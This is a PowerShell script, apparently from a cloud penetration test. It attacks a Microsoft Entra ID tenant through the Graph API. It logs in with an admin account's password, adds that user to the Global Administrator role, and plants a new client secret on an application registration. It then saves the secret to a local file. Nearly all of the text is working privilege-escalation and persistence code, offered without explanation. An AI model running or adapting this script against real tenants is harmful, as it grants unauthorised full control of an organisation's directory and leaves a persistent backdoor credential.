$ErrorActionPreference='Continue'
$T='074e3f93-4944-43f3-9f8d-6847e6bd7e04'
$G='https://graph.microsoft.com/v1.0'
# 1) egress check + fresh adm token
try{ $ip=(Invoke-RestMethod -Uri 'https://api.ipify.org' -TimeoutSec 20); "EGRESS=$ip" }catch{ "EGRESS_ERR" }
$b=@{grant_type='password';client_id='04b07795-8ddb-461a-bbee-02f9e1bf7b46';username='adm.r.cruz@mizanchain.com';password='<adm.r.cruz cloud password>';scope='https://graph.microsoft.com/.default'}
try{ $r=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b -TimeoutSec 40 }catch{ "ADM_ROPC_ERR " + $_.ErrorDetails.Message; exit }
$t=$r.access_token; "ADM_ROPC_OK len=" + $t.Length
$h=@{Authorization='Bearer '+$t}
$d=Invoke-RestMethod -Uri "$G/directoryRoles?`$select=displayName,id,roleTemplateId" -Headers $h -TimeoutSec 30
$d.value | ForEach-Object { "ROLE " + $_.displayName + ' ' + $_.roleTemplateId }
$ga=($d.value | Where-Object {$_.roleTemplateId -eq '62e90394-69f5-4237-9190-012177145e10'}).id
$aa=($d.value | Where-Object {$_.roleTemplateId -eq '9b895d92-2cd3-44c7-9d02-a6ac2d5ea5c3'}).id
$me=Invoke-RestMethod -Uri "$G/me?`$select=id,userPrincipalName" -Headers $h -TimeoutSec 30
"ME=" + $me.userPrincipalName + ' ' + $me.id
"GAID=$ga AAID=$aa"
# 2) add self to GA
$j=@{'@odata.id'="https://graph.microsoft.com/v1.0/directoryObjects/$($me.id)"} | ConvertTo-Json
if($ga){ try{ Invoke-RestMethod -Method Post -Uri "$G/directoryRoles/$ga/members/`$ref" -Headers $h -Body $j -ContentType 'application/json' -TimeoutSec 40; "GA_ADD_OK" }catch{ "GA_ADD_ERR " + $_.ErrorDetails.Message } }
# 3) fresh token and retry addPassword
Start-Sleep -Seconds 8
$r=Invoke-RestMethod -Method Post -Uri "https://login.microsoftonline.com/$T/oauth2/v2.0/token" -Body $b -TimeoutSec 40
$t2=$r.access_token
$h2=@{Authorization='Bearer '+$t2}
$body=@{passwordCredential=@{displayName='pentest-i251'}} | ConvertTo-Json -Depth 4
try{
  $r2=Invoke-WebRequest -Method Post -Uri "$G/applications/5e40f32a-d206-4c88-a4de-12b4536a1056/addPassword" -Headers $h2 -Body $body -ContentType 'application/json' -TimeoutSec 45
  $o=$r2.Content | ConvertFrom-Json
  Set-Content -Path 'C:\Temp\sv.secret' -Value $o.secretText -NoNewline
  "ADD_OK keyId=" + $o.keyId + ' len=' + $o.secretText.Length
}catch{
  "ADD_STATUS " + [int]$_.Exception.Response.StatusCode
  $sr=New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream()); "ADD_BODY " + $sr.ReadToEnd()
}
"== END"
